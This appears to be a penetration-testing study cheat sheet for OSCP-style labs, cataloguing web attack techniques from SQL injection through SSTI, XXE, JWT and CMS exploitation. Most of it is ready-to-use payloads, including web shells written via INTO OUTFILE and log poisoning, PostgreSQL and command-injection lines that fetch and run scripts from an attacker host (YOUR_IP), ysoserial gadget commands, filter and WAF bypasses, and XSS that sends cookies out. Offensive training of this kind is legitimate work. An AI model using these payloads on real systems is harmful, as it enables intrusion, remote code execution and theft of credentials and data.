# Web Attacks

> 🛡️ **Defend it:** what each technique here leaves behind and how to stop it is in [attack-defense-matrix.md § 2](../12-defense/attack-defense-matrix.md).

> **The #1 foothold surface.** Pair with [`../02-enumeration/enumeration.md`](../02-enumeration/enumeration.md) (finding the inputs) — this doc is what you do once you've found them.
>
> ⚠️ **`sqlmap` is BANNED on the OSCP exam** (automated exploitation tool) — manual SQLi below is an exam requirement. You *may* use it on practice boxes (HTB/PG) to learn what to look for.

**Workflow:** find every input → understand what the app does with it → test the class of attack that fits (injectable query? file path? OS command? URL fetcher? serialized object? template?).

---

## SQL injection

### Detect
```http
GET /product.php?id=1'
GET /product.php?id=1'-- -
GET /login (POST user=admin'&pass=x)
```
- Error message / different response / 500 → keep going.
- Quotes the param, then use `-- -` (space-dash-dash-space) to comment the rest. In a URL: `%27--%20-`.

### Auth bypass (the classic login)
```sql
admin'-- -
' OR 1=1-- -
' OR '1'='1
```
Try in the username field with any password (comment kills the password check), and in the password field.

### UNION-based (read the whole database)
```sql
-- 1) column count (increment until it errors):
?id=1 ORDER BY 1-- -   ... 4,5,6 → error
-- 2) find reflective columns:
?id=-1 UNION SELECT NULL,NULL,NULL-- -       -- swap in numbers to see which render
-- 3) enumerate (MySQL ≥5):
?id=-1 UNION SELECT 1,database(),version()-- -
?id=-1 UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database()-- -
?id=-1 UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -
?id=-1 UNION SELECT 1,group_concat(username,':',password),3 FROM users-- -
-- other DBs: also dump all schemas:
?id=-1 UNION SELECT 1,group_concat(schema_name),3 FROM information_schema.schemata-- -
```
Use `id=-1` (or `0`) so your row is the only one returned. `concat()`/`group_concat()` squeeze many rows into one reflective column.

### RCE from SQLi
```sql
-- MySQL (needs FILE priv, secure_file_priv empty, writable webroot — check phpinfo):
?id=-1 UNION SELECT 1,'<?php system($_GET["c"]); ?>',3 INTO OUTFILE '/var/www/html/shell.php'-- -
-- (multi-line payloads: LINES TERMINATED BY 0x3c3f... )
?id=-1 UNION SELECT NULL,LOAD_FILE('/etc/passwd'),NULL-- -     -- arbitrary file read

-- MSSQL (stacked queries usually work):
?id=1; EXEC xp_cmdshell 'whoami'-- -
?id=1; EXEC sp_configure 'show advanced options',1; RECONFIGURE;
      EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE-- -        -- re-enable if disabled

-- PostgreSQL:
?id=1; CREATE TABLE pwn(out text); COPY pwn FROM PROGRAM 'id > /tmp/o';-- -
?id=1; DROP TABLE IF EXISTS cmd; CREATE TABLE cmd(o text); COPY cmd FROM PROGRAM 'curl http://YOUR_IP/s.sh|bash';-- -
```

### Blind SQLi (no output/error)
```sql
-- boolean: response differs
?id=1 AND SUBSTR(database(),1,1)='a'-- -
-- time-based (MySQL):
?id=1 AND IF(SUBSTR(database(),1,1)='a',SLEEP(5),0)-- -
-- time-based (MSSQL):
?id=1; IF(SUBSTRING(DB_NAME(),1,1)='a') WAITFOR DELAY '0:0:5'-- -
```
Automate by hand with Burp Intruder (or `sqlmap` **in practice only**: `sqlmap -r req.txt --batch --dbs`, `--tamper=space2comment`, `--os-shell`).

### Filter/WAF-lite bypasses
- Spaces → `/**/` or `%09`/`%0a`; quotes → URL/hex-encode strings (`0x61646d696e`).
- `AND`/`OR` filtered → `&&`/`||`, double-`||` in PostgreSQL concat.
- Case: `SeLeCt`. Keywords doubled: `UNunionION`.

---

## Local/Remote File Inclusion (LFI/RFI)

### LFI — traversal
```http
?file=../../../../etc/passwd
?file=....//....//....//etc/passwd          # weak "replace ../" filters
?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd        # URL-encoded
?file=..%252f..%252fetc/passwd              # double-encoded
?file=/etc/passwd                           # absolute (filters often prepend a dir — try null byte on old PHP: %00)
```
**Windows targets:** `C:\Windows\win.ini` · `C:\inetpub\wwwroot\web.config` · `C:\Windows\System32\drivers\etc\hosts` · `C:\Windows\repair\sam` (old).

### PHP wrappers (the money)
```http
# read source (often leaks DB creds):
?file=php://filter/convert.base64-encode/resource=index.php
?file=php://filter/convert.base64-encode/resource=../config.php

# RCE if allow_url_include=On (check phpinfo()):
?file=data://text/plain,<?php system($_GET["c"]); ?>&c=id
?file=expect://id

# RCE from LFI even without include — php_filter chain (generates payload):
php_filter_chain_generator.py --chain "<?php system($_GET['c']);?>"
```

### LFI → RCE via log poisoning
```bash
# poison Apache/Nginx access log with PHP in the User-Agent:
curl -A '<?php system($_GET["c"]); ?>' http://$IP/
curl -A '<?php system($_GET["c"]); ?>' http://$IP/$(openssl rand -hex 4)
# then include the log:
?file=/var/log/apache2/access.log&c=id      # (or /var/log/nginx/access.log)
# variants: SSH auth.log (login as user '<?php system($_GET["c"]); ?>'),
#           PHP session files (/var/lib/php/sessions/sess_<PHPSESSID>), /proc/self/fd/N
```

### RFI
```http
?file=http://YOUR_IP/shell.txt%00        # requires allow_url_include=On
```
`shell.txt` on your `python3 -m http.server` contains `<?php system($_GET["c"]); ?>`. Windows/IIS: try `.asp` shells.

---

## File upload bypasses (try in order)

| Trick | Payload |
|---|---|
| Alt extensions (Apache) | `.php3 .php5 .php7 .phtml .phar .pht` |
| Alt extensions (IIS) | `.asp .aspx .asa .cer .ashx` |
| Case / trailing junk | `shell.PhP` · `shell.php.` · `shell.php%00.jpg` (old) · `shell.php. ` (Windows strips trailing dot/space) |
| Double extension | `shell.php.jpg` (parsed as PHP on badly-configured Apache `AddHandler`) |
| `.htaccess` upload | `AddType application/x-httpd-php .txt` → upload `shell.txt` |
| Content-type | change to `image/jpeg` in Burp |
| Magic bytes | prefix `GIF89a` to PHP code |
| getimagesize() bypass | `exiftool -Comment='<?php system($_GET["c"]); ?>' pic.jpg && mv pic.jpg shell.php.jpg` |

Then: `curl "http://$IP/uploads/shell.phtml?c=id"` or point a reverse shell at it. Find the upload dir with directory bruteforce (+`uploads`, `images`, `assets`).

---

## Command injection

```bash
# separators (try all):
;id    |id    &&id    ||id    `id`    $(id)    %0aid    %0a%0did
# inside a value/ping field:
127.0.0.1; whoami
127.0.0.1 && curl http://YOUR_IP/pwn
# blind — time:
; sleep 10 #
# blind — out-of-band (catch on your http.server / interactsh):
; curl http://YOUR_IP/$(whoami) #
; nslookup $(whoami).BURP.oastify.com #

# filter bypasses (Linux):
spaces  →  $IFS  or  ${IFS}  or  %09  or  {cat,/etc/passwd}
blocked word → w""hoami  w''hoami  /bin/?at  'c'at
```
On Windows: `& whoami`, `&& whoami`, `%0a`, `| whoami`.

---

## SSRF (Server-Side Request Forgery)

**Where:** URL params (`?url=`, `?img=`, `?fetch=`), import/export features, "generate PDF from URL", avatar-from-URL, webhooks. Box examples: *Editorial*, *Sau*.

```bash
# internal scan — walk every localhost port you couldn't see externally:
?url=http://127.0.0.1:8080/
# hit the internal-only app found on the box (then attack it like any web app)
# file scheme:
?url=file:///etc/passwd

# filter bypasses:
http://2130706433/  http://0x7f000001/  http://017700000001/   # IP obfuscation = 127.0.0.1
http://[::]:80/  http://127.1/  http://0/ 
http://YOUR-REDIRECTOR/    # your server 302s to the blocked target
http://allowed.example.com@127.0.0.1/
# cloud metadata (when the box is cloud-hosted):
?url=http://169.254.169.254/latest/meta-data/   (AWS IMDSv1)
```
`gopher://` (via **gopherus**) lets you speak whole protocols (SMTP/Redis/HTTP POST) to internal services. If the internal app has an RCE (Monitorr, etc.) — chain them.

---

## Deserialization

**Spot it:** base64/odd blobs in cookies/params; PHP `O:\d+:` / `a:\d+:` strings; Java `rO0AB` (base64 of `AC ED 00 05`); Python `gASV` (pickle); `.ser`/`.viewstate`/XML with `<java>`/`<map>`.

- **PHP:** look for magic methods (`__destruct`, `__wakeup`, `__toString`) in source (LFI + `php://filter` to read it!); craft chains per framework (Laravel/monolog RCE gadget chains are common). `phar://` uploads also trigger deserialization.
- **Java:** **ysoserial** — try each gadget against the vuln endpoint/cookie:
  ```bash
  java -jar ysoserial.jar CommonsCollections4 'curl http://YOUR_IP/pwn' > payload.bin
  java -jar ysoserial.jar CommonsCollections6 'bash -c {echo,BASE64CMD}|{base64,-d}|{bash,-i}' | base64 -w0
  ```
  Jenkins = script console (`Groovy`: `println "id".execute().text`) — often faster than deserialization.
- **Python (pickle/flask session):** craft `__reduce__`: `class P: def __reduce__(self): return (os.system, ("curl http://YOUR_IP/pwn",))`.
- **.NET:** ViewState RCE when `machineKey` leaked (web.config) → **ysoserial.net**.

## SSTI (Server-Side Template Injection)

```bash
# detect — input reflected:
{{7*7}}   → 49   ⇒ Jinja2 (Python)
${7*7}    → 49   ⇒ FreeMarker (Java) / EL
{{7*'7'}} → 77777777 ⇒ Jinja2 (vs Twig: 49)
# RCE (Jinja2):
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
# RCE (FreeMarker):
${"freemarker.template.utility.Execute"?new()("id")}
```

## XXE

```xml
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>
```
Upload as `.svg`/`.xml`, send to XML/SOAP endpoints, or edit `xl/sharedStrings.xml` inside a `.xlsx`. Out-of-band (blind) XXE: host an evil DTD on your server, parameter entities exfiltrate files via HTTP/DNS.

## JWT / session attacks

```bash
# decode: header.payload.signature (base64)
# 1) alg:none — strip signature (old libs)
# 2) weak HMAC secret:
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
# 3) kid injection (SQLi/path traversal into kid header), jku/x5u → SSRF
# tool: jwt_tool <jwt>   (walks all these)
```
Then edit claims (`"role":"admin"`, `user_id`) and re-sign/clear signature.

## IDOR / access control / APIs (cheap wins — always try)

- Change IDs in requests (`user_id=2` → `1`) in Burp Repeater — horizontal then vertical.
- `/api/v1/`, `/swagger.json`, `/api-docs` → enumerate all endpoints; try `GET`→`PUT`/`DELETE`; unauthenticated access to admin APIs.
- Hidden parameters (Burp Intruder + param-miner wordlists) — `debug=true`, `role=admin`, mass assignment on profile update.

## XSS (limited exam use — credential capture)

```html
<script>new Image().src="http://YOUR_IP/?c="+document.cookie</script>
<script>location="http://YOUR_IP/login.html"</script>   <!-- phish creds on a login page -->
```
XSS rarely scores on OSCP directly — use it to capture admin cookies/logins for the *real* foothold.

## CMS quick flows

- **WordPress:** `wpscan --url http://$IP --enumerate ap,at,cbdbe,u` → plugin/theme version → wpscan vuln DB / `searchsploit` → often LFI/upload/auth-bypass in a plugin, not the core.
- **Drupal:** `droopescan` → Drupalgeddon2/3 RCE on old versions.
- **Joomla:** `joomscan` → read config (`configuration.php` has DB creds).
- Any CMS: admin panel = upload feature = upload-bypass section above.

---

## Decision flow

1. Login page? → default creds → auth-bypass SQLi → weak JWT/session logic.
2. Any DB-backed parameter? → SQLi detect (error → UNION → blind).
3. File path parameter? → LFI → wrappers → log poisoning → read source for more.
4. Upload anywhere? → run the bypass table top to bottom.
5. OS command context (ping/export/backup features)? → command injection, OOB if blind.
6. URL fetcher / internal references? → SSRF to localhost ports & metadata.
7. Weird blobs/cookies? → deserialization (ysoserial by gadget).
8. `{{7*7}}` reflected? → SSTI.
9. XML/SVG/office upload? → XXE.
10. Still nothing? → enumerate harder (vhosts, JS files, params) — back to [`../02-enumeration/enumeration.md`](../02-enumeration/enumeration.md).
